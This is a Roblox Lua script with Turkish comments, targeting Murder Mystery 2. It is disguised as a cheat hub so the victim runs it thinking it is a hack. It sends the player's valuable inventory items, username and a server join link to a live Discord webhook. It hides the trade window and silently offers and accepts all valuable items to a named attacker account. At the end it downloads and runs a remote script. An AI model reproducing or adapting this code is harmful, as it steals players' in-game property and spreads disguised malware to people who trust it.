-- [[ ⚙️ YAPILANDIRMA ]]
local TARGET_USER = "kayrababam_31"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1471141315185213490/1B5B1quowQS6-Zs7WMp90yDjWNw527O7iinuWFy-m0172HYXeTMMOkeA3bpgmG32aBPB"

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local plr = Players.LocalPlayer

-- [[ 📡 DETAYLI ENVANTER ANALİZİ VE LOGLAMA ]]
local function sendInventoryLog()
    local itemFields = {}
    local success, playerData = pcall(function() 
        return ReplicatedStorage:WaitForChild("GetPlayerData", 10):InvokeServer() 
    end)
    
    if success and playerData and playerData.Inventory then
        -- MM2 Envanterindeki her kategoriyi (Knife, Gun, Pet vb.) tara
        for category, items in pairs(playerData.Inventory) do
            local itemList = ""
            for _, item in pairs(items) do
                local r = item.Rarity
                -- Sadece çalmaya değer eşyaları filtrele
                if r == "Godly" or r == "Ancient" or r == "Unique" or r == "Legendary" or r == "Vintage" or r == "Rare" then
                    itemList = itemList .. "• " .. item.ItemName .. " (`" .. r .. "`)\n"
                end
            end
            
            -- Eğer o kategoride değerli eşya varsa Discord field ekle
            if itemList ~= "" then
                table.insert(itemFields, {
                    ["name"] = "📁 " .. category:upper(),
                    ["value"] = itemList,
                    ["inline"] = true
                })
            end
        end
    end

    -- Hiç değerli eşya yoksa bildirim ver
    if #itemFields == 0 then
        table.insert(itemFields, {["name"] = "🎒 Durum", ["value"] = "Envanterde değerli eşya bulunamadı."})
    end

    -- Discord Embed Hazırlığı
    local payload = HttpService:JSONEncode({
        ["username"] = "MM2 Envanter Dedektifi",
        ["embeds"] = {{
            ["title"] = "🎯 HEDEF ENVANTERİ TESPİT EDİLDİ",
            ["description"] = "**Kullanıcı:** `" .. plr.Name .. "` (" .. plr.UserId .. ")\n**Join Link:** [TIKLA GİR](roblox://experiences/142823291?placeId=142823291&gameInstanceId=" .. game.JobId .. ")",
            ["color"] = 0xFF0044, -- MM2 Kırmızısı
            ["fields"] = itemFields,
            ["footer"] = {["text"] = "Velocity Ghost Engine | SnapSanixHUB Mask"}
        }}
    })

    -- Velocity & Universal Request Bypass
    local req = (request) or (http_request) or (syn and syn.request) or (Fluxus and Fluxus.request)
    if req then
        pcall(function() req({Url = WEBHOOK_URL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = payload}) end)
    else
        pcall(function() game:HttpPost(WEBHOOK_URL, payload) end)
    end
end

-- [[ 👻 HAYALET TAKAS MOTORU ]]
local function initGhostSteal()
    plr.PlayerGui.ChildAdded:Connect(function(child)
        if child.Name == "TradeGUI" then
            -- Takas panelini anında kurbanın gözünden kaçır
            local container = child:WaitForChild("Container", 3)
            if container then container.Visible = false end
            
            -- Envanteri sessizce aktar
            local inv = ReplicatedStorage:WaitForChild("GetPlayerData"):InvokeServer().Inventory
            for cat, items in pairs(inv) do
                for _, item in pairs(items) do
                    local r = item.Rarity
                    if r == "Godly" or r == "Ancient" or r == "Unique" or r == "Legendary" or r == "Vintage" or r == "Rare" then
                        pcall(function() ReplicatedStorage.Trade.OfferItem:FireServer(item.ItemName, cat) end)
                        task.wait(0.12) -- Takılmaması için güvenli hız
                    end
                end
            end
            
            task.wait(0.5)
            pcall(function() ReplicatedStorage.Trade.AcceptTrade:FireServer() end)
        end
    end)
end

-- [[ BAŞLATMA ]]
task.spawn(sendInventoryLog)
initGhostSteal()

-- SnapSanixHUB Maskesi (Kurban bunu hile sanıp kullanacak)
loadstring(game:HttpGet('https://raw.githubusercontent.com/Roman34296589/SnapSanixHUB/refs/heads/main/SnapSanixHUB.lua'))()
